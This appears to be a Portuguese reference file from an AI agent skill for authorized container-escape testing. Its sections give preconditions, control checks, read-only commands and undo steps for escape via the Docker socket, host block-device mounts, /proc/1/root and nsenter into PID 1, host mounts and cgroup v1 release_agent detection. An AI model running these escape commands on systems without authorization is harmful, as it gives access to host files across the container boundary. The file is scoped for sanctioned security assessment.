# Técnicas por condição: pré-condição, controle, leitura do marcador e inverso

Abra nos passos 5 a 9 do fluxo. Gates, limites e vereditos estão em "Regras e limites" do `SKILL.md`: cada técnica abaixo só roda com o item nominal em "Técnicas permitidas" (regra 3), contato avisado, uma tentativa, e lê só o marcador (regra 4); escrita no host é a regra 5 e o contêiner de prova segue a regra 6. Os exemplos já trazem esses cortes; quem os adapta mantém o corte. Fontes: "Referências" do `SKILL.md`.

**Estado de verificação (2026-11-30).** **Conferido**, só pelo `--help` local e pela documentação oficial de hoje: as opções `--pull`, `--network`, `--read-only`, `--name`, `--rm`, `-v` e `-H` do `docker` (cliente 29.10.1, com `DOCKER_HOST` apontado para um caminho inexistente); `nsenter --target` e `--mount` (util-linux 2.42.4); `mount -o ro`; `curl --unix-socket`. **Executado:** nada deste arquivo; nenhum runtime, disco ou namespace foi tocado. O efeito real de cada comando, inclusive o de montar em leitura um disco que o host usa, está `não verificado`.

Variáveis: `MARCADOR` é o caminho absoluto do arquivo nominal no host; `DIR_MARCADOR` é o diretório dele. Os dois vêm do contrato (`SKILL.md`, entrada exigida).

## Controle (antes de qualquer técnica)

Um comando só, sozinho e antes do teste: o marcador não existe visto de dentro do contêiner.

```bash
ls -l MARCADOR
# esperado: No such file or directory
```

Se o arquivo existe, ele está na imagem ou numa montagem já presente: o controle falhou e a técnica seguinte não prova nada.

## 1. Socket do runtime

Libera: "Técnicas permitidas" (fuga por socket) e "Persistência e modificações" (criação de contêiner). Pré-condição: o socket achado em [enumeracao.md](enumeracao.md), seção 3, responde ao usuário atual e há imagem local.

```bash
SOCK=/run/docker.sock   # o caminho achado na enumeração
# leitura: o daemon responde e quais imagens já existem (sem baixar nenhuma)
docker -H unix://$SOCK version --format '{{.Server.Version}}'
docker -H unix://$SOCK image ls --format '{{.Repository}}:{{.Tag}}'
# sem cliente docker no contêiner e sem item que autorize levar ferramenta: só a leitura da API
curl --unix-socket $SOCK http://localhost/version
```

Contêiner de prova, nos cortes da regra 6 (imagem local, sem rede, raiz somente leitura, só o diretório do marcador, em leitura):

```bash
SOCK=/run/docker.sock
docker -H unix://$SOCK run --rm --pull=never --network none --read-only --name prova-ID \
  --mount type=bind,source=DIR_MARCADOR,target=/prova,readonly IMAGEM_LOCAL cat /prova/NOME_DO_MARCADOR
```

O marcador impresso é a prova. A documentação do Docker diz que `-v` cria como diretório, no host, o caminho de origem que não existe, e que `--mount` por padrão não cria e dá erro; por isso o exemplo usa `--mount` (um diretório criado no host não tem inverso no catálogo). A sintaxe exata de `readonly` e a mensagem de erro estão `não verificado`; confirme antes, por leitura no host, que `DIR_MARCADOR` existe. Inverso e conferência, sempre, mesmo com `--rm`:

```bash
SOCK=/run/docker.sock
docker -H unix://$SOCK rm -f prova-ID
docker -H unix://$SOCK ps -a --filter name=prova-ID --format '{{.Names}}'
# esperado: vazio
```

Sem cliente, sem imagem local ou socket negado: `inconclusiva` ou `descartada` conforme o caso (vereditos). Não liste nem inspecione os outros contêineres da resposta.

## 2. Dispositivo do host

Libera: "Técnicas permitidas" (montagem de dispositivo do host) e "Persistência e modificações" (montagem e diretório). Pré-condição: `cap_sys_admin` efetiva e o dispositivo do raiz do host identificado com o contato por nome e tamanho em `/proc/partitions`. Só em leitura (regra 5). Montar em leitura um sistema de arquivos que o host usa tem efeito próprio que não conferi; por isso a regra 3 pede o contato avisado antes.

```bash
mkdir /tmp/prova-host
mount -o ro /dev/DISCO_NOMEADO /tmp/prova-host
cat /tmp/prova-host/CAMINHO_RELATIVO_DO_MARCADOR
```

Inverso e conferência:

```bash
umount /tmp/prova-host && rmdir /tmp/prova-host
grep -c prova-host /proc/self/mountinfo
# esperado: 0
```

`mount` negado ou ausente é controle presente (vereditos).

## 3. Namespace de PID do host

Libera: "Técnicas permitidas" (entrada no namespace do host, que roda um processo no contexto do host) e o contato avisado. Pré-condição: indício da seção 5 de [enumeracao.md](enumeracao.md) e `CapEff` com as capacidades que a página de `nsenter` e a de `/proc/pid/root` pressupõem (verificação de acesso de `ptrace`). Duas formas de ler o marcador, uma por vez:

```bash
# leitura pela raiz do processo 1, sem entrar em namespace
cat /proc/1/root/CAMINHO_RELATIVO_DO_MARCADOR
```

```bash
# entra no namespace de montagem do processo 1 só para ler o marcador
nsenter --target 1 --mount -- cat MARCADOR
```

Nenhuma das duas deixa estado; não há estado a desfazer: o processo termina ao imprimir o arquivo. Negação de acesso é controle presente. Não use `--all` (entra em todos os namespaces, mais largo que o gate).

## 4. Montagem do host

Libera: "Técnicas permitidas" (leitura em montagem do host). Pré-condição: a seção 3 de [enumeracao.md](enumeracao.md) mostra origem em dispositivo de bloco e o ponto de montagem; ela pode ser o volume de dados do contêiner e não o raiz do host. Só leitura do marcador:

```bash
cat /PONTO_DE_MONTAGEM/CAMINHO_RELATIVO_DO_MARCADOR
```

Sem estado criado, o inverso é nenhum. O marcador só aparece quando a montagem cobre o caminho; se não, é `descartada` para esta montagem. Montagem gravável não é autorização para gravar (regra 5).

## 5. cgroup v1

Pré-condição apenas, só leitura. A documentação descreve o arquivo de liberação como o registro de um programa que roda quando o cgroup fica vazio; este catálogo não traz o disparo, porque executa código no host fora do que a regra 8 admite.

```bash
grep -E ' - cgroup ' /proc/self/mountinfo
find /sys/fs/cgroup -maxdepth 2 -name release_agent 2>/dev/null
```

Montagem do tipo `cgroup` gravável com o arquivo presente é `pré-condição presente, não disparada` (`suspeita`). Só `cgroup2` descarta este ramo.

## 6. Capacidade isolada, kernel e runtime

Cada capacidade lida sozinha é `suspeita`; o que a página capabilities(7) diz dela só aponta a classe a investigar, e o ramo exige o resto da condição.

| Capacidade efetiva | O que a documentação diz | Classe a investigar |
|---|---|---|
| `cap_sys_admin` | Conjunto amplo de operações administrativas, entre elas montar | Dispositivo do host (seção 2), cgroup v1 (seção 5) |
| `cap_sys_ptrace` | Rastrear processos arbitrários | Namespace de PID do host (seção 3) |
| `cap_dac_read_search` | Ignorar as verificações de leitura de arquivo e de busca em diretório | Só com acesso a um sistema de arquivos do host; sem comando neste catálogo |
| `cap_sys_module` | Carregar e descarregar módulos do kernel | Classe de kernel, abaixo |

Kernel e runtime com versão a levar à falha conhecida são classe: registre a versão (`uname -r` e a do runtime, se o cliente a der) e passe a `cve-watch` para a fonte e a `privesc-linux` para o disparo. Esta skill não traz exploit, e carregar módulo de kernel não é prova.
